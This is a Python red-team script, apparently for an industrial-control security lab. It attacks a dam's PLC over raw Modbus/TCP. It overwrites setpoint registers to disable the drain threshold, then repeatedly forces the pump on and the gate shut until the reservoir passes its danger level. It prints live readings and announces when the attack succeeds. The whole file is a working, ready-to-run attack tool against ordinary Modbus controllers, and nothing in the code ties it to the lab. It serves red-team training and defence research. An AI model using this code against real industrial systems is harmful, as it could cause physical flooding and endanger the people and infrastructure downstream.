#!/usr/bin/env python3
"""
RED TEAM — Attack 1: Unauthorized Command / Manipulation of Control.

MITRE ATT&CK for ICS:
  T0831 Manipulation of Control, T0836 Modify Parameter, T0855 Unauthorized
  Command Message.

The attacker, having found the PLC in Phase 0 recon, now WRITES to its Modbus
holding registers to push the reservoir out of its safe operating band:

  1. FC 16 (write multiple registers): rewrite the controller's setpoints
     (registers 3,4) so the "drain" threshold is effectively disabled.
  2. FC 06 (write single register): force the pump ON (reg 1) and the gate
     SHUT (reg 2), and hold those commands so the PLC's bang-bang loop never
     re-actuates. The tank fills past the danger line -> overflow / incident.

This is threat-informed, NOT a reproduction of any real malware. It is a
generic "write the registers the PLC obeys" technique against a lab PLC.

Everything printed is REAL: each level reading comes back over Modbus from the
victim; nothing is simulated on the attacker side.

Written for Python 3.6.3 (the ControlThings VM). Stdlib only, raw-socket Modbus.

Usage (on the ControlThings VM):
    python3 attack1_unauthorized_write.py 192.168.84.153
    python3 attack1_unauthorized_write.py 192.168.84.153 --port 5020 --hold 25
"""

import argparse
import socket
import struct
import sys
import time


R_LEVEL, R_PUMP, R_GATE, R_SP_LOW, R_SP_HIGH = 0, 1, 2, 3, 4
DANGER_LEVEL = 90.0


class ModbusError(Exception):
    pass


def _recv_exactly(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ModbusError("connection closed mid-response")
        buf += chunk
    return buf


def _txn(sock, pdu, tid, unit):
    mbap = struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit)
    sock.sendall(mbap + pdu)
    header = _recv_exactly(sock, 6)
    _tid, _proto, length = struct.unpack(">HHH", header)
    body = _recv_exactly(sock, length)      # unit + PDU
    fc = body[1]
    if fc & 0x80:
        raise ModbusError("Modbus exception, code %d" % body[2])
    return body


def read_holding(sock, start, count, unit=1, tid=1):
    body = _txn(sock, struct.pack(">BHH", 0x03, start, count), tid, unit)
    byte_count = body[2]
    data = body[3:3 + byte_count]
    return [struct.unpack(">H", data[i:i + 2])[0] for i in range(0, len(data), 2)]


def write_single(sock, addr, value, unit=1, tid=1):
    """Function code 0x06 — write a single holding register."""
    _txn(sock, struct.pack(">BHH", 0x06, addr, value & 0xFFFF), tid, unit)


def write_multiple(sock, addr, values, unit=1, tid=1):
    """Function code 0x10 (16) — write multiple holding registers."""
    body = struct.pack(">BHHB", 0x10, addr, len(values), len(values) * 2)
    for v in values:
        body += struct.pack(">H", v & 0xFFFF)
    _txn(sock, body, tid, unit)


def read_level(sock, unit, tid):
    return read_holding(sock, 0, 5, unit=unit, tid=tid)


def main():
    ap = argparse.ArgumentParser(description="Attack 1: unauthorized write (T0831).")
    ap.add_argument("host", nargs="?", default="192.168.84.153",
                    help="dam PLC IP (default 192.168.84.153)")
    ap.add_argument("--port", type=int, default=5020, help="Modbus/TCP port")
    ap.add_argument("--unit", type=int, default=1, help="Modbus unit/device id")
    ap.add_argument("--hold", type=float, default=25.0,
                    help="max seconds to hold the malicious commands")
    ap.add_argument("--interval", type=float, default=0.4,
                    help="seconds between command writes")
    args = ap.parse_args()

    print("=" * 64)
    print(" RED TEAM — Attack 1: Unauthorized Write (T0831 / T0836 / T0855)")
    print(" Target %s:%d  (generic fictional dam, isolated lab)" % (args.host, args.port))
    print("=" * 64)

    s = socket.create_connection((args.host, args.port), timeout=3.0)
    s.settimeout(3.0)
    try:
        before = read_level(s, args.unit, 1)
        print("\n[*] Pre-attack state: level=%.1f%%  pump=%d  gate=%d  setpt[%.0f-%.0f]"
              % (before[R_LEVEL] / 10.0, before[R_PUMP], before[R_GATE],
                 before[R_SP_LOW] / 10.0, before[R_SP_HIGH] / 10.0))

        # Step 1 — disable the drain band via setpoint tampering (FC16).
        print("\n[1] FC16 write setpoints regs[3:4] <- [900, 999]  "
              "(band -> 90.0-99.9%%, drain effectively disabled)")
        write_multiple(s, R_SP_LOW, [900, 999], unit=args.unit, tid=2)

        # Step 2 — force pump ON / gate SHUT and HOLD (FC06), until overflow.
        print("[2] FC06 force pump=1 (reg1) and gate=0 (reg2), holding the "
              "commands so the PLC never drains...\n")
        t0 = time.time()
        tid = 10
        overflow = False
        while time.time() - t0 < args.hold:
            write_single(s, R_PUMP, 1, unit=args.unit, tid=tid)
            write_single(s, R_GATE, 0, unit=args.unit, tid=tid + 1)
            tid += 2
            regs = read_level(s, args.unit, tid)
            tid += 1
            level = regs[R_LEVEL] / 10.0
            danger = "  <-- OVERFLOW" if level >= DANGER_LEVEL else ""
            print("    t=%5.1fs  level=%5.1f%%  pump=%d gate=%3d%%%s"
                  % (time.time() - t0, level, regs[R_PUMP], regs[R_GATE], danger))
            if level >= DANGER_LEVEL:
                overflow = True
                break
            time.sleep(args.interval)

        after = read_level(s, args.unit, 9999)
        print("\n" + "-" * 64)
        if overflow:
            print("[+] ATTACK SUCCEEDED: reservoir driven to %.1f%% (>= %.0f%% danger)."
                  % (after[R_LEVEL] / 10.0, DANGER_LEVEL))
            print("    The PLC obeyed attacker-written registers. On an UNDEFENDED")
            print("    dam this is a silent overflow/incident.")
        else:
            print("[-] Level did not reach the danger line within --hold seconds")
            print("    (now %.1f%%). Increase --hold, or the dam may be defended."
                  % (after[R_LEVEL] / 10.0))
        print("-" * 64)
        return 0 if overflow else 2
    finally:
        s.close()


if __name__ == "__main__":
    sys.exit(main())
